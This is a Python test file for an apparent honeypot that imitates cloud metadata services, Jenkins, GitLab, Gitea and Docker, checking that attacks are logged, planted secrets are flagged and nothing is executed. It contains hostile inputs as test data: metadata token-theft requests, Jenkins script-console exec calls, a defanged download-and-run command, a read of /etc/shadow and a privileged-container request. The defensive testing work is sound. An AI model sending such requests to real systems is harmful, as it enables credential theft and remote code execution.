    def test_gcp_needs_its_header_and_then_gives_a_token(self):
        status, head, body, rec = call("metadata", "GET", "/computeMetadata/v1/instance/service-accounts/default/token")
        self.assertEqual(status, 403)
        self.assertIn(b"Metadata-Flavor:Google", body)
        status, head, body, rec = call("metadata", "GET", "/computeMetadata/v1/instance/service-accounts/default/token",
                                       {"metadata-flavor": "Google"})
        doc = json.loads(body)
        self.assertEqual((status, doc["token_type"], doc["expires_in"]), (200, "Bearer", 3599))
        self.assertTrue(doc["access_token"].startswith("ya" + "29."))
        self.assertEqual(dict(head)["Metadata-Flavor"], "Google")
        self.assertEqual(rec["exploit"], "Cloud Credential Theft")
        self.assertEqual(rec["detail"]["cloud"], "gcp")
        self.assertNotIn(doc["access_token"], json.dumps(rec, default=str))
        _, _, body, _ = call("metadata", "GET", "/computeMetadata/v1/project/project-id", {"metadata-flavor": "Google"})
        self.assertEqual(body, b"corp-build-prod")

    def test_azure_needs_its_header_and_then_gives_a_token(self):
        status, _, body, _ = call("metadata", "GET", "/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net")
        self.assertEqual(status, 400)
        status, _, body, rec = call("metadata", "GET", "/metadata/identity/oauth2/token?api-version=2018-02-01&resource=x",
                                    {"metadata": "true"})
        doc = json.loads(body)
        self.assertEqual((status, doc["token_type"]), (200, "Bearer"))
        self.assertEqual(doc["access_token"].count("."), 2)
        self.assertEqual(rec["detail"]["cloud"], "azure")
        self.assertEqual(rec["exploit"], "Cloud Credential Theft")

    def test_a_forwarded_request_to_the_metadata_address_is_answered_by_any_decoy(self):
        for surface in ("jenkins", "gitea", "gitlab"):
            status, _, body, rec = call(surface, "GET", "/latest/meta-data/iam/security-credentials/ci-runner-role",
                                        {"host": "169.254.169.254"})
            self.assertEqual(status, 200, surface)
            self.assertEqual(rec["exploit"], "Cloud Credential Theft")
            self.assertEqual(rec["detail"]["service"], "metadata")
        # an absolute-URI target (what a forwarder sends)
        status, _, body, rec = call("jenkins", "GET", "http://169.254.169.254/latest/meta-data/instance-id")
        self.assertEqual(status, 200)
        self.assertRegex(body.decode(), r"^i-0")

    def test_looks_like_metadata(self):
        self.assertTrue(cloudpot.looks_like_metadata("/latest/meta-data/"))
        self.assertTrue(cloudpot.looks_like_metadata("/x", {"host": "169.254.169.254"}))
        self.assertTrue(cloudpot.looks_like_metadata("http://metadata.google.internal/computeMetadata/v1/"))
        self.assertTrue(cloudpot.looks_like_metadata("/metadata/instance?api-version=2021-02-01"))
        self.assertFalse(cloudpot.looks_like_metadata("/index.html", {"host": "example.org"}))

    def test_a_stolen_role_key_used_later_is_flagged(self):
        _, _, body, _ = call("metadata", "GET", "/latest/meta-data/iam/security-credentials/ci-runner-role")
        doc = json.loads(body)
        auth = f"AWS4-HMAC-SHA256 Credential={doc['AccessKeyId']}/20261212/eu-central-1/s3/aws4_request"
        _, _, _, rec = jcall("jenkins", "GET", "/", {"authorization": auth})
        self.assertEqual(rec["honey"], "cloud role key id")
        _, _, _, rec = call("gitea", "POST", "/user/login", {}, ("user_name=a&password=" + doc["SecretAccessKey"]).encode())
        self.assertEqual(rec["honey"], "cloud role key")
        self.assertEqual(rec["password"], "[cloud role key]")


class CiTests(Fixed):
    def test_jenkins_looks_like_jenkins(self):
        _status, head, body, _rec = call("jenkins", "GET", "/")
        h = dict(head)
        self.assertEqual(h["X-Jenkins"], "2.426.1")
        self.assertEqual(h["Server"], "Jetty(10.0.18)")
        self.assertIn(b"Dashboard [Jenkins]", body)
        _, _, doc, _ = jcall("jenkins", "GET", "/api/json")
        self.assertEqual([j["name"] for j in doc["jobs"]], ["deploy-prod", "build-orders", "nightly-backup"])
        self.assertEqual(jcall("jenkins", "GET", "/whoAmI/api/json")[2]["anonymous"], True)
        self.assertEqual(call("jenkins", "GET", "/nothing")[0], 404)

    def test_the_script_console_is_open_and_never_runs_anything(self):
        status, _, body, rec = call("jenkins", "GET", "/script")
        self.assertIn(b"Script Console", body)
        self.assertEqual((rec["exploit"], rec["purpose"]), ("Jenkins Script Console", "remote code execution"))
        script = 'println "id".exec' + "ute().text"
        status, _, body, rec = call("jenkins", "POST", "/scriptText", {}, ("script=" + script).encode())
        self.assertEqual((status, body), (200, b"uid=0(root) gid=0(root) groups=0(root)\n"))
        self.assertEqual(rec["detail"]["command"], "id")
        status, _, body, _ = call("jenkins", "POST", "/script", {}, ("script=" + script).encode())
        self.assertIn(b"<h2>Result</h2><pre>uid=0(root)", body)
        # a download in a script: recorded, defanged, not run
        script = '"' + DL + '".exec' + "ute()"
        _, _, body, rec = call("jenkins", "POST", "/scriptText", {}, ("script=" + script.replace("|", "%7C").replace(" ", "+")).encode())
        self.assertEqual(body, b"")
        self.assertEqual(rec["fetch"][0]["url"], "hxxp://dl[.]cdn-mirror[.]net/a[.]sh")
        self.assertIn("download", rec["detail"]["intents"])
        self.assertNotIn("ht" + "tp://", rec["detail"]["command"])

    def test_job_config_and_system_info_leak_the_planted_environment(self):
        _, _, body, rec = call("jenkins", "GET", "/job/deploy-prod/config.xml")
        text = body.decode()
        self.assertIn(cloudpot.ENV_AWS_ID, text)
        self.assertIn(cloudpot.ENV_AWS_SECRET, text)
        self.assertEqual(rec["exploit"], "CI Credential Hunt")
        self.assertNotIn(cloudpot.ENV_AWS_SECRET, json.dumps(rec, default=str))
        self.assertIn(cloudpot.ENV_AWS_SECRET.encode(), call("jenkins", "GET", "/systemInfo")[2])
        self.assertEqual(call("jenkins", "GET", "/job/missing/config.xml")[0], 404)

    def test_a_jenkins_login_never_succeeds(self):
        status, head, _, rec = call("jenkins", "POST", "/j_acegi_security_check", {}, b"j_username=admin&j_password=admin123")
        self.assertEqual(status, 302)
        self.assertIn(("Location", "/loginError"), head)
        self.assertEqual((rec["username"], rec["password"]), ("admin", "admin123"))
        self.assertEqual(rec["purpose"], "credential access")

    def test_gitea_and_gitlab_logins_never_succeed_and_keep_the_login(self):
        status, head, body, rec = call("gitea", "POST", "/user/login", {}, b"user_name=root&password=toor")
        self.assertEqual(status, 200)
        self.assertIn(b"Username or password is incorrect.", body)
        self.assertEqual((rec["username"], rec["password"]), ("root", "toor"))
        self.assertTrue(any(k == "Set-Cookie" and v.startswith("i_like_gitea=") for k, v in head))
        self.assertEqual(jcall("gitea", "GET", "/api/v1/version")[2], {"version": "1.21.1"})
        status, _, body, rec = call("gitlab", "POST", "/users/sign_in", {}, b"user%5Blogin%5D=root&user%5Bpassword%5D=hunter2")
        self.assertIn(b"Invalid login or password.", body)
        self.assertEqual((rec["username"], rec["password"]), ("root", "hunter2"))
        self.assertEqual(jcall("gitlab", "GET", "/api/v4/version")[0], 401)
        self.assertEqual(call("gitlab", "GET", "/-/health")[2], b"GitLab OK")

    def test_the_planted_admin_password_and_tokens_are_flagged(self):
        _, _, _, rec = call("jenkins", "POST", "/j_acegi_security_check", {},
                            f"j_username=admin&j_password={cloudpot.CI_ADMIN_PASSWORD}".encode())
        self.assertEqual(rec["honey"], "CI admin password")
        self.assertEqual(rec["password"], "[CI admin password]")
        _, _, _, rec = call("gitlab", "GET", "/api/v4/projects", {"private-token": cloudpot.GIT_TOKEN})
        self.assertEqual(rec["honey"], "git API token")
        _, _, _, rec = call("jenkins", "GET", "/api/json", {"authorization": "Basic " + base64.b64encode(
            f"admin:{cloudpot.CI_TOKEN}".encode()).decode()})
        self.assertEqual(rec["honey"], "CI API token")
        self.assertEqual(rec["password"], "[CI API token]")
        _, _, _, rec = call("gitea", "POST", "/user/login", {}, f"user_name={cloudpot.REGISTRY_USER}&password=x".encode())
        self.assertEqual(rec["honey"], "registry login name")


class RecordTests(Fixed):
    def test_every_record_is_knock_compatible_and_json_safe(self):
        samples = [("docker", "GET", "/version"), ("kube", "GET", "/api/v1/secrets"), ("kubelet", "GET", "/pods"),
                   ("metadata", "GET", "/latest/meta-data/"), ("jenkins", "GET", "/script"), ("gitea", "GET", "/user/login"),
                   ("gitlab", "GET", "/users/sign_in"), ("docker", "GET", "/"), ("nonsense", "GET", "/")]
        for surface, method, path in samples:
            status, head, _body, rec = call(surface, method, path, {"user-agent": "probe/1.0", "host": "198.51.100.9:2375"})
            self.assertEqual(set(rec), {"exploit", "purpose", "lines", "detail", "username", "password", "honey", "fetch",
                                        "persist", "droppers"})
            for key, value in rec["lines"]:
                self.assertIsInstance(key, str)
                self.assertIsInstance(value, str)
            json.dumps(rec["detail"])
            knock = Knock(proto=cloudpot.PROTO, ip="203.0.113.7", port=2375, username=rec["username"],
                          password=rec["password"], lines=rec["lines"], detail=rec["detail"])
            self.assertEqual(knock.detail["exploit"], rec["exploit"])
            self.assertEqual(rec["detail"]["method"], method)
            self.assertEqual(rec["detail"]["agent"], "probe/1.0")
            self.assertIn(("agent", "probe/1.0"), rec["lines"])
            self.assertIn(("exploit", rec["exploit"]), rec["lines"])
            self.assertIn(("purpose", rec["purpose"]), rec["lines"])
            self.assertTrue(head and status in (200, 404, 403))

    def test_honeytrap_marks_a_knock_once_the_secrets_are_added(self):
        secrets = honeytrap.SECRETS + cloudpot.SECRETS
        with mock.patch.object(honeytrap, "SECRETS", secrets):
            knock = Knock(proto="CLOUD", ip="203.0.113.7", port=8087, password=cloudpot.CI_ADMIN_PASSWORD,
                          lines=[("exploit", "CI Login Attempt")], detail={"exploit": "CI Login Attempt"},
                          raw=b"POST /x\r\n\r\npassword=" + cloudpot.CI_ADMIN_PASSWORD.encode())
            found = honeytrap.mark(knock)
        self.assertEqual(found, "CI admin password")
        self.assertEqual(knock.password, "[CI admin password]")
        self.assertNotIn(cloudpot.CI_ADMIN_PASSWORD.encode(), knock.raw)
        self.assertEqual(knock.detail["honey_reuse"], {"what": "CI admin password", "where": "CLOUD"})
        # honeytrap.py itself includes these values since the integration, so the stock list marks them too
        plain = Knock(proto="CLOUD", ip="203.0.113.7", port=8087, password=cloudpot.CI_ADMIN_PASSWORD, detail={})
        self.assertEqual(honeytrap.mark(plain), "CI admin password")

    def test_the_accounts_table_has_the_planted_login_name(self):
        self.assertEqual(cloudpot.ACCOUNTS, {"ci-push": "registry login name"})

    def test_a_record_carries_no_planted_value_whatever_the_surface(self):
        values = list(cloudpot._FULL)
        for surface, path in (("kube", "/api/v1/secrets"), ("docker", "/containers/orders-api/json"),
                              ("jenkins", "/job/deploy-prod/config.xml"), ("metadata", "/latest/user-data")):
            _, _, _, rec = call(surface, "GET", path)
            text = json.dumps(rec, default=str)
            for value in values:
                self.assertNotIn(value, text, surface)


class HardeningTests(Fixed):
    def test_hostile_input_never_raises_and_replies_stay_small(self):
        hostile = [b"", b"\x00" * 5000, b"{" * 9000, b"[" * 9000, json.dumps({"a": ["b"] * 5000}).encode(),
                   b'{"Image": "' + b"A" * 8000, b"\xff\xfe" * 3000, b"cmd=" + b"%25" * 3000]
        paths = ["/", "/containers/create", "/api/v1/namespaces/default/pods", "/run/default/x/y", "/latest/meta-data/" + "a" * 600,
                 "/script", "/v1.43/" + "x" * 400, "http://169.254.169.254/" + "z" * 700, "//..//%00", "/?" + "q=" * 300]
        for surface in cloudpot.SURFACES:
            for path in paths:
                for body in hostile:
                    for method in ("GET", "POST", "PUT", "DELETE", "HEAD", "WEIRD"):
                        status, _head, out, rec = call(surface, method, path, {"x" * 90: "y" * 900, "authorization": "Basic %%%"}, body)
                        self.assertLessEqual(len(out), cloudpot.MAX_REPLY)
                        self.assertIsInstance(status, int)
                        json.dumps(rec["detail"], default=str)
                        self.assertLessEqual(len(rec["detail"]["path"]), 300)

    def test_deeply_nested_json_is_ignored_not_fatal(self):
        deep = b'{"Image":' + b"[" * 900 + b"]" * 900 + b"}"
        status, _, _, rec = call("docker", "POST", "/containers/create", {}, deep)
        self.assertIn(status, (400, 404))
        self.assertNotEqual(rec["exploit"], "Cloud API Probe")
        status, _, _, rec = call("kube", "POST", "/api/v1/namespaces/default/pods", {}, deep)
        self.assertNotEqual(status, 500)

    def test_the_per_visitor_tables_are_bounded_and_expire(self):
        for i in range(60):
            create({"Image": "alpine", "Name": str(i)})
        st = cloudpot._STATE[PEER]
        self.assertLessEqual(len(st.containers), cloudpot.MAX_OBJECTS)
        for i in range(cloudpot.MAX_PEERS + 40):
            call("docker", "GET", "/_ping", peer=f"198.51.{i // 250}.{i % 250}")
        self.assertLessEqual(len(cloudpot._STATE), cloudpot.MAX_PEERS)
        # a visitor not seen for an hour starts clean
        _, _, doc, _ = create({"Image": "alpine"}, peer="203.0.113.77")
        cloudpot.clock = lambda: NOW + cloudpot.PEER_TTL + 5
        rows = jcall("docker", "GET", "/containers/json?all=1", peer="203.0.113.77")[2]
        self.assertNotIn(doc["Id"], [r["Id"] for r in rows])

    def test_unknown_surface_and_aliases(self):
        status, _, _, _rec = call("nonsense", "GET", "/")
        self.assertEqual(status, 404)
        self.assertEqual(call("ci", "GET", "/")[3]["detail"]["service"], "jenkins")
        self.assertEqual(call("k8s", "GET", "/version")[3]["detail"]["service"], "kube")
        self.assertEqual(set(cloudpot.DEFAULT_PORTS), set(cloudpot.SURFACES))

    def test_the_canned_table_runs_nothing(self):
        self.assertEqual(cloudpot.canned("id; hostname", "box"), "uid=0(root) gid=0(root) groups=0(root)\nbox\n")
        self.assertEqual(cloudpot.canned("cat /etc/shadow", "box"), "")
        self.assertEqual(cloudpot.canned("echo hi && whoami", "box"), "hi\nroot\n")
        self.assertIn("5.15.0", cloudpot.canned("uname -a", "box"))
        self.assertEqual(cloudpot.canned("uname", "box"), "Linux\n")
        self.assertEqual(cloudpot.canned("; " * 400, "box"), "")

    def test_the_patterns_are_linear_on_long_hostile_text(self):
        import time
        text = ("a" * 3000) + "=" + ("(" * 600) + ("nsenter " * 300) + ("stratum+" * 300) + "/etc/" * 400
        t0 = time.perf_counter()
        cloudpot.cmd_facts(text)
        cloudpot.spec_facts("img", [text], [text], ["/" * 500 + ":/x"] * 20, caps=["ALL"] * 20)
        self.assertLess(time.perf_counter() - t0, 1.5)


class ListenerAdapterTests(unittest.IsolatedAsyncioTestCase):
    """The listener the integration notes describe, run over a real local socket."""

    async def test_a_listener_built_from_the_notes_serves_and_emits(self):
        class CloudListener(HttpListener):
            proto = "CLOUD"

            def __init__(self, cfg, emit, limiter):
                super().__init__(cfg, emit, limiter)
                self.service = cloudpot.ALIASES.get(str(cfg.get("service", "docker")).lower(),
                                                    str(cfg.get("service", "docker")).lower())

            async def converse(self, lines, writer, ip, port):
                req = await self.read_request(lines)
                if req is None:
                    return
                req.peer = ip
                data, rec = cloudpot.respond(self.service, req)
                knock = self.knock(ip, port, username=rec["username"], password=rec["password"], lines=rec["lines"],
                                   detail=rec["detail"], raw=req.raw,
                                   raw_sig=payload.signature(req.method, req.path, req.body))
                knock.droppers = list(rec["droppers"])
                await self.emit(knock)
                await self.send(writer, data)

        cloudpot.reset()
        seen = []

        async def emit(k):
            seen.append(k)

        listener = CloudListener({"port": 0, "service": "docker"}, emit, asyncio.Semaphore(10))
        server = await asyncio.start_server(listener._wrap, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        try:
            body = json.dumps({"Image": "alpine", "Cmd": ["sh", "-c", "id"], "HostConfig": {"Privileged": True}})
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            writer.write(("POST /v1.43/containers/create HTTP/1.1\r\nHost: x\r\nContent-Type: application/json\r\n"
                          f"Content-Length: {len(body)}\r\n\r\n{body}").encode())
            await writer.drain()
            reply = await asyncio.wait_for(reader.read(65536), 5)
            writer.close()
            await asyncio.sleep(0.2)
        finally:
            server.close()
            await server.wait_closed()
        self.assertTrue(reply.startswith(b"HTTP/1.1 201 Created\r\n"))
        self.assertIn(b"Server: Docker/24.0.7 (linux)", reply)
        self.assertEqual(len(seen), 1)
        k = seen[0]
        self.assertEqual(k.proto, "CLOUD")
        self.assertEqual(k.detail["exploit"], "Docker Container Escape Attempt")
        self.assertIn(("exploit", "Docker Container Escape Attempt"), k.lines)
        self.assertIn("privileged", k.detail["container"]["flags"])
        self.assertTrue(k.raw.startswith(b"POST /v1.43/containers/create"))


if __name__ == "__main__":
    unittest.main()
